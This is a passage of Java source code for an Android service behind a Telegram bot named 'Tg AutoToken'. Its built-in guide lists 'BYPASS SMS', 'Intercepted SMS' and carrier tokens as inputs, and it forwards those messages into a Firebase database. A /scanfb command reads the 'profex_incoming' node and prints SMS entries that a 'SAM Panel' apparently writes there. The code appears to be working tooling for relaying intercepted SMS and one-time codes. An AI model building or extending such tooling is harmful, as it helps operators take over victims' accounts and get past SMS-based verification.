            || t.equals("📢 Add Channel")
            || t.equals("📲 Set Device ID")
            || t.startsWith("📶 SIM")
            || t.contains("Start Session")
            || t.contains("Stop Session")
            || t.equals("📊 Status")
            || t.contains("Delete Firebase")
            || t.equals("📖 Guide");
    }

    // ── Reply-keyboard button handler ─────────────────────────────────────────

    private void handleButtonText(String chatId, String rawText) {
        // Normalise: strip variation selectors so emoji matching is reliable
        String text = normalizeBtn(rawText);

        if (text.contains("Start Session")) {
            startSession(chatId);
            return;
        }
        if (text.contains("Stop Session")) {
            bot.sendMessage(chatId, "⏹ Stopping session…",
                    TelegramBot.mainKeyboard(config.getSim(), false));
            stopSession();
            return;
        }
        if (text.startsWith("📶 SIM")) {
            int currentSim = text.contains("2") ? 2 : 1;
            int newSim = (currentSim == 1) ? 2 : 1;
            config.setSim(newSim);
            log("📶 SIM toggled to " + newSim);
            sendMainMenu(chatId, "✅ Switched to SIM " + newSim + ".");
            return;
        }
        if (text.equals("📊 Status")) {
            sendMainMenu(chatId, null);
            return;
        }
        if (text.contains("Add Firebase") || text.contains("Setup Firebase")) {
            awaitingInput.put(chatId, AWAIT_FIREBASE);
            bot.sendMessage(chatId,
                    "🔥 <b>Set Firebase URL</b>\n\n"
                  + "Send me the Firebase Realtime Database base URL.\n"
                  + "Example:\n"
                  + "<code>https://your-project-default-rtdb.firebaseio.com</code>");
            return;
        }
        if (text.equals("📢 Add Channel")) {
            awaitingInput.put(chatId, AWAIT_CHANNEL);
            bot.sendMessage(chatId,
                    "📢 <b>Link a Telegram Channel</b>\n\n"
                  + "1️⃣ Add this bot as <b>Admin</b> to your channel\n"
                  + "2️⃣ Send me the channel username or numeric ID.\n\n"
                  + "Examples:\n"
                  + "• <code>@mychannel</code>\n"
                  + "• <code>-1001234567890</code>\n\n"
                  + "Once linked, every message posted to that channel "
                  + "will be automatically processed.");
            return;
        }
        if (text.equals("📲 Set Device ID")) {
            awaitingInput.put(chatId, AWAIT_DEVICE);
            bot.sendMessage(chatId,
                    "📲 <b>Set Device ID</b>\n\n"
                  + "Send me the Device ID registered in your Firebase.\n"
                  + "Example: <code>device_abc123</code>");
            return;
        }
        if (text.contains("Delete Firebase")) {
            config.setFirebaseUrl("");
            config.setDeviceId("");
            log("🗑️ Firebase config cleared");
            sendMainMenu(chatId, "🗑️ Firebase URL and Device ID cleared.");
            return;
        }
        if (text.equals("📖 Guide")) {
            bot.sendMessage(chatId,
                    "📖 <b>How to use Tg AutoToken</b>\n\n"
                  + "1️⃣ Tap <b>🔥 Add Firebase</b> and send your Firebase URL\n"
                  + "2️⃣ Tap <b>📲 Set Device ID</b> and send your Device ID\n"
                  + "3️⃣ Select SIM slot with the <b>📶 SIM</b> button\n"
                  + "4️⃣ Tap <b>▶️ Start Session</b>\n"
                  + "5️⃣ Forward SMS/token messages into this chat\n\n"
                  + "<b>Supported formats:</b>\n"
                  + "• 📱 BYPASS SMS\n"
                  + "• 📩 Intercepted SMS\n"
                  + "• 🔑 SkillX Token\n"
                  + "• 📶 Airtel Token\n"
                  + "• Standard OTP SMS",
                    TelegramBot.mainKeyboard(config.getSim(), sessionActive.get()));
        }
    }

    // ── Inline callback handler (kept for any legacy inline buttons) ──────────

    private void handleCallback(String chatId, String data) {
        // Legacy inline button support — routes to same logic as button text
        switch (data) {
            case "cmd_start":  handleButtonText(chatId, "▶️ Start Session"); break;
            case "cmd_stop":   handleButtonText(chatId, "⏹ Stop Session");  break;
            case "cmd_status": handleButtonText(chatId, "📊 Status");        break;
        }
    }

    // ── Config input handler (runs after user sends value following a prompt) ─

    private void handleConfigInput(String chatId, String field, String value) {
        switch (field) {
            case AWAIT_FIREBASE:
                // Strip trailing slash / .json if pasted by mistake
                String fbUrl = value.trim();
                if (fbUrl.endsWith(".json")) fbUrl = fbUrl.substring(0, fbUrl.lastIndexOf('/'));
                if (fbUrl.endsWith("/"))     fbUrl = fbUrl.substring(0, fbUrl.length() - 1);
                config.setFirebaseUrl(fbUrl);
                log("🔗 Firebase URL saved");
                sendMainMenu(chatId, "✅ Firebase URL saved:\n<code>" + fbUrl + "</code>");
                break;

            case AWAIT_DEVICE:
                config.setDeviceId(value.trim());
                log("📲 Device ID saved: " + value.trim());
                sendMainMenu(chatId, "✅ Device ID saved: <code>" + value.trim() + "</code>");
                break;

            case AWAIT_CHANNEL:
                String channelId = value.trim();
                config.setChannelId(channelId);
                // Also save this DM as owner so channel replies come back here
                if (config.getOwnerChatId().isEmpty()) {
                    config.setOwnerChatId(chatId);
                }
                log("📢 Channel linked: " + channelId);
                sendMainMenu(chatId,
                        "✅ <b>Channel linked:</b> <code>" + channelId + "</code>\n\n"
                      + "📋 <b>What happens next:</b>\n"
                      + "• Post a token/SMS to that channel\n"
                      + "• Bot will forward it to Firebase automatically\n"
                      + "• You'll get a ✅ or ❌ reply <b>here in this DM</b>\n\n"
                      + "⚠️ Make sure the bot is <b>Admin</b> in the channel.");
                break;
        }
    }

    // ── Command handler ───────────────────────────────────────────────────────

    private void handleCommand(String chatId, String cmd) {
        switch (cmd.toLowerCase().split("\\s+")[0]) {
            case "/start":
            case "/ping":
            case "/menu":
                sendMainMenu(chatId, null);
                break;
            case "/status":
                sendMainMenu(chatId, null);
                break;
            case "/stop":
                bot.sendMessage(chatId, "⏹ Stopping session…");
                stopSession();
                break;
            case "/scanfb":
                handleScanFb(chatId);
                break;
            default:
                break;
        }
    }

    /**
     * Debug: reads the entire device node from Firebase and reports all keys found.
     * Use this to discover what path SAM Panel writes incoming SMS to.
     * Usage: /scanfb
     */
    private void handleScanFb(String chatId) {
        if (!config.isFullyConfigured()) {
            bot.sendMessage(chatId, "⚠️ Firebase URL and Device ID must be set first.");
            return;
        }
        bot.sendMessage(chatId, "🔍 Scanning Firebase root node…");
        try {
            String baseUrl = config.getFirebaseUrl()
                    .replaceAll("/\\.json(\\?.*)?$", "")
                    .replaceAll("/$", "");
            okhttp3.OkHttpClient client = new okhttp3.OkHttpClient();

            // 1. Scan root keys (shallow=true avoids downloading all data)
            String rootUrl = baseUrl + "/.json?shallow=true";
            okhttp3.Request req = new okhttp3.Request.Builder().url(rootUrl).get().build();
            try (okhttp3.Response resp = client.newCall(req).execute()) {
                if (!resp.isSuccessful() || resp.body() == null) {
                    bot.sendMessage(chatId, "❌ Firebase root read failed: HTTP " + resp.code());
                    return;
                }
                String raw = resp.body().string();
                if (raw.equals("null") || raw.isEmpty()) {
                    bot.sendMessage(chatId, "⚠️ Firebase root is empty.");
                    return;
                }

                JSONObject root = new JSONObject(raw);
                java.util.List<String> rootKeys = new java.util.ArrayList<>();
                java.util.Iterator<String> it = root.keys();
                while (it.hasNext()) rootKeys.add(it.next());
                java.util.Collections.sort(rootKeys);

                StringBuilder sb = new StringBuilder("✅ <b>Firebase root keys:</b>\n\n");
                for (String k : rootKeys) {
                    sb.append("📂 <code>").append(k).append("</code>\n");
                }
                bot.sendMessage(chatId, sb.toString());
            }

            // 2. Scan profex_incoming bucket keys (shallow)
            String piUrl = baseUrl + "/profex_incoming.json?shallow=true";
            okhttp3.Request req2 = new okhttp3.Request.Builder().url(piUrl).get().build();
            try (okhttp3.Response resp2 = client.newCall(req2).execute()) {
                String raw2 = resp2.body() != null ? resp2.body().string() : "null";
                if (!raw2.equals("null") && !raw2.isEmpty() && !raw2.equals("{}")) {
                    bot.sendMessage(chatId,
                            "📂 <b>profex_incoming buckets:</b>\n<code>"
                            + raw2.substring(0, Math.min(raw2.length(), 800)) + "</code>");

                    // 3. Peek latest SMS entry from each bucket
                    try {
                        JSONObject bucketsObj = new JSONObject(raw2);
                        java.util.Iterator<String> bIt = bucketsObj.keys();
                        int bCount = 0;
                        while (bIt.hasNext() && bCount < 3) {
                            String bKey = bIt.next();
                            String bUrl = baseUrl + "/profex_incoming/" + bKey + ".json";
                            okhttp3.Request req3 = new okhttp3.Request.Builder().url(bUrl).get().build();
                            try (okhttp3.Response resp3 = client.newCall(req3).execute()) {
                                String raw3 = resp3.body() != null ? resp3.body().string() : "null";
                                if (!raw3.equals("null") && !raw3.isEmpty() && !raw3.equals("{}")) {
                                    bot.sendMessage(chatId,
                                            "🔍 <b>profex_incoming/" + bKey + ":</b>\n<code>"
                                            + raw3.substring(0, Math.min(raw3.length(), 800)) + "</code>");
                                }
                            } catch (Exception ignored) { }
                            bCount++;
                        }
                    } catch (Exception ignored) { }
                } else {
                    bot.sendMessage(chatId, "📂 <code>profex_incoming</code> → empty/null");
                }
            }

        } catch (Exception e) {
            bot.sendMessage(chatId, "❌ Scan error: " + e.getMessage());
        }
    }

    /** Sends the main menu card, optionally prepending a one-line notice. */
    private void sendMainMenu(String chatId, String notice) {
        String menuText = TelegramBot.buildMenuText(
                config.getFirebaseUrl(), config.getDeviceId(),
                config.getChannelId(),
                config.getSim(), sessionActive.get(), processedCount);
        if (notice != null && !notice.isEmpty()) {
            menuText = notice + "\n\n" + menuText;
        }
        String keyboard = TelegramBot.mainKeyboard(config.getSim(), sessionActive.get());
        bot.sendMessage(chatId, menuText, keyboard);
    }

    // ── Notifications ─────────────────────────────────────────────────────────

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID, "Bot Service", NotificationManager.IMPORTANCE_LOW);
            ch.setDescription("Tg AutoToken polling service");
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification(String status) {
        Intent openApp = new Intent(this, MainActivity.class);
        PendingIntent pi = PendingIntent.getActivity(this, 0, openApp,
                PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);

        Intent stopIntent = new Intent(this, BotService.class);
        stopIntent.setAction(ACTION_STOP);
        PendingIntent stopPi = PendingIntent.getService(this, 1, stopIntent,
                PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);

        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("Tg AutoToken")
                .setContentText(status)
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .setContentIntent(pi)
                .addAction(android.R.drawable.ic_delete, "Stop", stopPi)
                .setOngoing(true)
                .setSilent(true)
                .build();
    }

    private void updateNotification(String status) {
        NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
        if (nm != null) nm.notify(NOTIF_ID, buildNotification(status));
    }

    // ── Broadcast helpers ─────────────────────────────────────────────────────

    private void log(String msg) {
        String line = "[" + timeFmt.format(new Date()) + "] " + msg;
        // Store in buffer so MainActivity can replay on resume
        synchronized (logBuffer) {
            logBuffer.addLast(line);
            while (logBuffer.size() > LOG_BUFFER_MAX) logBuffer.pollFirst();
        }
        Intent i = new Intent(BROADCAST_LOG);
        i.setPackage(getPackageName());
        i.putExtra(EXTRA_LOG_MSG, line);
        sendBroadcast(i);
    }

    /** Called by MainActivity on resume — sends full log history. */
    public static void replayLog(android.content.Context ctx) {
        String[] lines;
        synchronized (logBuffer) {
            lines = logBuffer.toArray(new String[0]);
        }
        if (lines.length == 0) return;
        StringBuilder sb = new StringBuilder();
        for (String l : lines) sb.append(l).append("\n");
        Intent i = new Intent(BROADCAST_LOG_HISTORY);
        i.setPackage(ctx.getPackageName());
        i.putExtra(EXTRA_LOG_HISTORY, sb.toString());
        ctx.sendBroadcast(i);
    }

    private void broadcastState() {
        Intent i = new Intent(BROADCAST_STATE);
        i.setPackage(getPackageName());
        i.putExtra(EXTRA_RUNNING,   sessionActive.get());
        i.putExtra(EXTRA_PROCESSED, processedCount);
        sendBroadcast(i);
    }
}
